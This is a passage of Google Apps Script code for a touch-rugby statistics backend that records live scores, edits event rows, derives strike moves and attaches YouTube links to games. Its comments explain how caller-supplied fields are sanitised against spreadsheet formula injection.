    sheet.appendRow(LIVE_HEADERS);
  } else if (sheet.getLastColumn() < LIVE_HEADERS.length) {
    const existing = sheet.getLastColumn();
    sheet.getRange(1, existing + 1, 1, LIVE_HEADERS.length - existing).setValues([LIVE_HEADERS.slice(existing)]);
  }

  // action=live is a PUBLIC endpoint (no secret) that reads this sheet back
  // with getDisplayValues() — every field a caller supplies here is a formula
  // injection vector into a spreadsheet that also holds _groups (every
  // account's secret and role), so each one goes through sheetSafe(), same as
  // the playlist fields. Plain team names/scores/times/URLs never start with
  // =+-@/', so sheetSafe() is a no-op for them and they round-trip unchanged.
  const nowStr = new Date().toISOString();
  const safeSheetName = sheetSafe(sheetName);
  const newRow = [safeSheetName, sheetSafe(team1 || ''), sheetSafe(team2 || ''), sheetSafe(score1 || 0), sheetSafe(score2 || 0), sheetSafe(timeSeconds || 0), nowStr, sheetSafe(poss1 || 0), sheetSafe(poss2 || 0), sheetSafe(comps1 || 0), sheetSafe(comps2 || 0), '', sheetSafe(triesJson || '[]'), sheetSafe(youtubelink || '')];
  const values = sheet.getDataRange().getValues();

  const ytIdx = LIVE_HEADERS.length - 1; // Youtube Link is the last column

  // Match on the RAW name, not the sanitised one. sheetSafe works precisely
  // because Sheets treats the leading apostrophe as a format marker and drops
  // it from the stored value — so the cell reads back as the raw name, and a
  // comparison against the prefixed string could never match. Getting this
  // wrong turns every update for such a name into an appendRow, growing _live
  // without bound. clearLiveRow already keys off the raw name; this keeps them
  // agreeing.
  const key = String(sheetName == null ? '' : sheetName);

  for (let i = 1; i < values.length; i++) {
    if (String(values[i][0]) === key) {
      // Don't clobber a previously-set link with an empty update.
      if (!youtubelink && values[i][ytIdx]) newRow[ytIdx] = values[i][ytIdx];
      sheet.getRange(i + 1, 1, 1, newRow.length).setValues([newRow]);
      return;
    }
  }
  sheet.appendRow(newRow);
}

function clearLiveRow(sheetName) {
  const ss    = SpreadsheetApp.openById(CONTROL_SHEET_ID);
  const sheet = ss.getSheetByName(LIVE_SHEET);
  if (!sheet) return;
  const values = sheet.getDataRange().getValues();
  const hdrs   = values[0].map(h => String(h).toLowerCase().trim());
  const fi     = hdrs.indexOf('finished');
  const uai    = hdrs.indexOf('updated at');
  for (let i = 1; i < values.length; i++) {
    if (String(values[i][0]) === sheetName) {
      if (fi  >= 0) sheet.getRange(i + 1, fi  + 1).setValue('true');
      if (uai >= 0) sheet.getRange(i + 1, uai + 1).setValue(new Date().toISOString());
      return;
    }
  }
}

// ── Update Name/Comment on a specific row ──────────────────────
// Strike Move is derived, never taken at face value: a Try's move is its Name,
// and an event that can't carry a move (Game Event, To Review, an untagged
// Touch) must have none. Mirrors TR.strikeMoveOf / TR.countsAsAttempt in
// js/events.js exactly — test.js checks the two against each other over every
// type and name, so a change to one without the other fails the build.
//
// Every move-bearing type keeps its stored move: Turnover (6 Again included),
// Penalty Attack and Penalty Defence. A move was called in each, and in each it
// did not score. A Touch keeps one only when it was tagged with one.
var MOVE_BEARING_TYPES = ['Try', 'Turnover', 'Penalty Attack', 'Penalty Defence'];

function deriveStrikeMove(type, name, stored) {
  if (type === 'Try') return name || '';
  if (MOVE_BEARING_TYPES.indexOf(type) >= 0) return stored || '';
  if (type === 'Touch') return stored || '';
  return '';
}

// `match` (optional) pins the row: { row, type, name } — the sheet row number
// the caller read it at, and the Type / Name it had then. Time alone isn't
// unique (a touch and a 6 Again in the same second), so with `match` the row
// at that number is used only if it still has that time, type and name, else
// the first row that does; nothing is written when none does. Without it, the
// first row with that time, as before.
function updateRow(sheetName, time, name, comment, strikeMove, detail, match) {
  const ss    = SpreadsheetApp.openById(SHEET_ID);
  const sheet = ss.getSheetByName(sheetName);
  if (!sheet) return false;

  const values  = sheet.getDataRange().getDisplayValues();
  const headers = values[0].map(h => h.toLowerCase().trim());
  const timeIdx    = headers.indexOf('time');
  const nameIdx    = headers.indexOf('name');
  const commentIdx = headers.indexOf('comment');
  const typeIdx    = headers.indexOf('type');
  const strikeIdx  = headers.indexOf('strike move');
  let   detailIdx  = headers.indexOf('detail');
  if (timeIdx < 0) return false;
  // A tab pushed before Detail existed gets the column the first time a
  // detail is written to it, rather than losing the edit.
  if (detail !== undefined && detailIdx < 0) {
    detailIdx = headers.length;
    sheet.getRange(1, detailIdx + 1).setValue('Detail');
  }

  const fits = i => String(values[i][timeIdx]) === String(time) && (!match ||
    ((match.type == null || typeIdx < 0 || String(values[i][typeIdx]) === String(match.type)) &&
     (match.name == null || nameIdx < 0 || String(values[i][nameIdx]) === String(match.name))));
  let hit = -1;
  if (match && match.row >= 2 && match.row <= values.length && fits(match.row - 1)) hit = match.row - 1;
  else for (let r = 1; r < values.length; r++) if (fits(r)) { hit = r; break; }

  if (hit < 0) return false;
  const i = hit;
  if (nameIdx    >= 0 && name    !== undefined) sheet.getRange(i + 1, nameIdx    + 1).setValue(name);
  if (commentIdx >= 0 && comment !== undefined) sheet.getRange(i + 1, commentIdx + 1).setValue(comment);
  if (detailIdx  >= 0 && detail  !== undefined) sheet.getRange(i + 1, detailIdx  + 1).setValue(detail);
  // Re-derive whenever the Name or the Strike Move itself was part of this
  // edit, so correcting a Try's Name repairs its move and turning a
  // Turnover into 6 Again clears one.
  if (typeIdx >= 0 && strikeIdx >= 0 && (name !== undefined || strikeMove !== undefined)) {
    const type    = values[i][typeIdx];
    const newName = name       !== undefined ? name       : values[i][nameIdx];
    const stored  = strikeMove !== undefined ? strikeMove : values[i][strikeIdx];
    sheet.getRange(i + 1, strikeIdx + 1).setValue(deriveStrikeMove(type, newName, stored));
  }
  return true;
}

// ── Attach a YouTube URL to a game ─────────────────────────────
// offsetSeconds: if non-zero, shifts every Time value in the game tab by
//                this amount so the sheet aligns with the video timeline.
function backfillYoutubeLink(sheetName, youtubeUrl, offsetSeconds) {
  const ss    = SpreadsheetApp.openById(SHEET_ID);
  const sheet = ss.getSheetByName(sheetName);
  if (!sheet) throw new Error(`Tab "${sheetName}" not found.`);
  if (!String(youtubeUrl || '').match(/(?:v=|youtu\.be\/|embed\/|live\/)([A-Za-z0-9_-]{11})/)) {
    throw new Error('Invalid YouTube URL — could not extract video ID.');
  }
  // Store the video URL and (non-destructively) the offset that aligns the video
  // to the game clock: videoTime = gameTime + offset. Event times stay in game
  // time, so this is reversible, keeps stats intact, and supports videos that
  // start after kickoff (negative offset → early events simply have no footage).
  const meta = { youtubelink: youtubeUrl };
  // Only touch the offset when the caller explicitly provided one, so a plain
  // URL update doesn't reset an existing alignment.
  if (offsetSeconds != null && offsetSeconds !== '') meta.videoOffset = Number(offsetSeconds) || 0;
  writeMeta(sheetName, meta);
  return 1;
}

function json(obj) {
  return ContentService
    .createTextOutput(JSON.stringify(obj))
    .setMimeType(ContentService.MimeType.JSON);
}
